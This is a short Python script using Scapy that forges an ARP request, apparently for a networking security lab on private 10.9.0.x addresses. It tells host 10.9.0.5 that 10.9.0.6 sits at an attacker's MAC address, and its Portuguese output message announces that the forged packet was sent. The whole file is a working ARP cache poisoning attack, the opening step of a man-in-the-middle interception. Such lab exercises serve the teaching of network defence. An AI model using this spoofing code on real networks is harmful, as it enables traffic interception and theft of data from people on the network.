from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

E = Ether(dst=MAC_A)
A = ARP()
A.op = 1
A.hwsrc = MAC_M
A.psrc = IP_B
A.pdst = IP_A

pkt = E / A
sendp(pkt, iface="eth0")
print("Pacote ARP request forjado enviado: %s esta em %s" % (IP_B, MAC_M))
